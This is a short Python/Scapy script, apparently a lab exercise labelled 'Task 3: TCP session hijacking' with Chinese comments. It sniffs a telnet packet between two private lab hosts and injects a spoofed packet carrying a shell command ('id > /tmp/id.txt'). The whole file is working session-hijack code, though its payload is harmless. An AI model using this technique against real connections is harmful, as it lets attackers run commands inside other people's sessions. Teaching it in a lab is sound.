#!/usr/bin/env python3
"""任务 3:TCP 会话劫持
嗅探客户端->服务器的报文,立刻注入命令。先用 touch /tmp/hijacked 验证,
后改为 id > /tmp/id.txt 验证命令执行者身份。
"""

from scapy.all import *

SERVER = "10.9.0.5"
CLIENT = "10.9.0.7"
IFACE = conf.route.route(SERVER)[0]

# 二选一:
# CMD = b"touch /tmp/hijacked\n"
CMD = b"id > /tmp/id.txt\n"

print("listening on", IFACE, "-- 现在去 telnet 窗口按一下回车")

pkt = sniff(iface=IFACE,
            filter=f"tcp and src host {CLIENT} and dst host {SERVER} and dst port 23",
            count=1)[0]

sport = pkt[TCP].sport
seq = pkt[TCP].seq + len(pkt[TCP].payload)
ack = pkt[TCP].ack
print(f"sport={sport} seq={seq} ack={ack} len={len(pkt[TCP].payload)}")

send(IP(src=CLIENT, dst=SERVER) /
     TCP(sport=sport, dport=23, flags="PA", seq=seq, ack=ack) / CMD,
     verbose=0)
print("injected")
